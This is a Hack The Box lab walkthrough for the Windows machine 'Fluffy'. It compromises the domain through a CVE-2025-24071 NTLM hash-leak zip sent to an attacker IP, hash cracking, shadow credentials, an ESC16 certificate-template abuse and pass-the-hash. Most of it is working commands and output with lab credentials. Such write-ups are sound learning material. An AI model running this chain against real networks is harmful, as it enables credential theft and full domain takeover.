---
title: "Hackthebox Fluffy Walkthrough"
description: "Hackthebox Fluffy Walkthrough"
date: 2026-11-24 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Fluffy,Walkthrough,Windows]
image :
    path : /assets/img/fluffy/banner.png
---

- Fluffy is a Windows Easy Level Machine . we are handed a set of credentials at the start , from there we abuse CVE-2025-24071 to leak a NetNTLMv2 hash out of an SMB share , crack it , and then walk an ADCS chain using shadow credentials and the ESC16 technique to finally become the domain Administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting off with the nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ nmap -sC -sV -p- 10.129.232.88 --min-rate=5000 -oN fluffy.nmap
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap
3268/tcp  open  ldap
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

- so a pretty standard domain controller layout for fluffy.htb . this box gives us a set of credentials to begin with , so i used them to look at the SMB shares .

```
j.fleischman:J0elTHEM4n1990!
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ smbmap -H 10.129.232.88 -u 'j.fleischman' -p 'J0elTHEM4n1990!'
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
	IT                                                	READ, WRITE	
	NETLOGON                                          	READ ONLY	Logon server share 
	SYSVOL                                            	READ ONLY	Logon server share 
```

- we have READ WRITE on the IT share which is interesting . let me pull everything down from it .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ smbclient \\\\10.129.232.88\\IT -U 'j.fleischman'
smb: \> ls
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 11:08:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 11:04:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 11:08:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 11:03:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 10:31:07 2025
smb: \> mget *
```

- the Upgrade_Notice.pdf is the hint here . it lists a bunch of CVEs that need patching , and the one that caught my eye was CVE-2025-24071 which is the windows file explorer NTLM hash disclosure bug .

![](/assets/img/fluffy/20251214223835.png)

![](/assets/img/fluffy/20251214224003.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- CVE-2025-24071 works by placing a specially crafted .library-ms file inside a zip . the moment the archive is extracted on the target , explorer tries to resolve the UNC path baked inside the library file and leaks the user's NetNTLMv2 hash to our SMB server . i used the metasploit module to build the malicious zip and start a capture server .

```
msf auxiliary(server/ntlm_hash_leak) > set ATTACKER_IP 10.10.14.22
msf auxiliary(server/ntlm_hash_leak) > set FILENAME exploit.zip
msf auxiliary(server/ntlm_hash_leak) > set LIBRARY_NAME malicious.library-ms
msf auxiliary(server/ntlm_hash_leak) > set SHARE_NAME shared
msf auxiliary(server/ntlm_hash_leak) > run
[*] Malicious ZIP file created: exploit.zip
```

- then i uploaded that zip into the IT share since we have write access , and waited for the box to process it .

```
smb: \> mput exploit.zip
Put file exploit.zip? y
```

- and the capture server caught the hash for p.agila .

```
[+] Received SMB connection on Auth Capture Server!
[SMB] NTLMv2-SSP Username   : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash       : p.agila::FLUFFY:1c57821937731a1e:...
```

![](/assets/img/fluffy/20251214225320.png)

- a quick hashcat run with mode 5600 broke it open .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
P.AGILA::FLUFFY:d00c2086db31b2cc:...:prometheusx-303
Status...........: Cracked
```

```
p.agila:prometheusx-303
```

- with a second set of creds i ran bloodhound to map out the domain . p.agila has rights over the Service Accounts group , and the service accounts themselves ( ca_svc , ldap_svc , winrm_svc ) are the path forward .

![](/assets/img/fluffy/20251214230409.png)

![](/assets/img/fluffy/20251214230528.png)

![](/assets/img/fluffy/20251214230709.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the plan here is that p.agila can add itself into the Service Accounts group , and that group has GenericWrite over the service accounts . GenericWrite lets us perform a shadow credentials attack , where we write a key credential to the target's msDS-KeyCredentialLink and then authenticate as them using PKINIT to pull their NT hash .

- first i added p.agila into the service accounts group with bloodyAD .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Academy/fluffy/ad]
└─$ bloodyAD -u p.agila -p prometheusx-303 -d fluffy.htb --host dc01.fluffy.htb add groupMember 'service accounts' p.agila
[+] p.agila added to service accounts
```

- now certipy can do the shadow credentials dance for us . i targeted winrm_svc and ca_svc and got both of their NT hashes back .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Academy/fluffy/ad]
└─$ certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p prometheusx-303 -account winrm_svc -dc-ip 10.129.232.88 -dc-host dc01.fluffy.htb
[*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
```

```
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

- the winrm_svc hash gives us a shell over winrm , so i logged in and grabbed the user flag .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Academy/fluffy/ad]
└─$ evil-winrm -i 10.129.232.88 -u 'winrm_svc' -H 33bd09dcd697600edf6b3a7af4875767
*Evil-WinRM* PS C:\Users\winrm_svc\Desktop> type user.txt
```

![](/assets/img/fluffy/20251215001122.png)

- now for root we go after the certificate authority . the ca_svc account is the one tied to ADCS , and running certipy find showed the CA is vulnerable to ESC16 . ESC16 is a misconfiguration where the CA does not embed the requester's SID into the certificate , so we can hijack the userPrincipalName of an account to impersonate anybody .

![](/assets/img/fluffy/20251215001654.png)

![](/assets/img/fluffy/20251215002024.png)

- the exploitation goes like this . since we have write over ca_svc , we first flip its userPrincipalName to administrator , then request a certificate as ca_svc , and because the UPN now says administrator the issued certificate maps to the domain admin . after that we flip the UPN back to avoid the conflict .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ certipy-ad account -u p.agila -p prometheusx-303  -dc-ip 10.129.232.88 -user ca_svc -upn administrator update
[*] Successfully updated 'ca_svc'
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ certipy-ad req -u ca_svc -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -ca fluffy-dc01-ca -template User -upn administrator -dc-ip 10.129.232.88
[*] Got certificate with UPN 'administrator'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ certipy-ad account -u p.agila -p prometheusx-303  -dc-ip 10.129.232.88 -user ca_svc -upn ca_svc update
[*] Successfully updated 'ca_svc'
```

- now i authenticate with that pfx and certipy hands me the administrator NT hash .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -username administrator -domain fluffy.htb
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

- pass the hash over winrm and we own the box .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Academy/fluffy]
└─$ evil-winrm -i 10.129.232.88 -u administrator -H 8da83a3fa618b6e3a00e93f676c92a6e
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
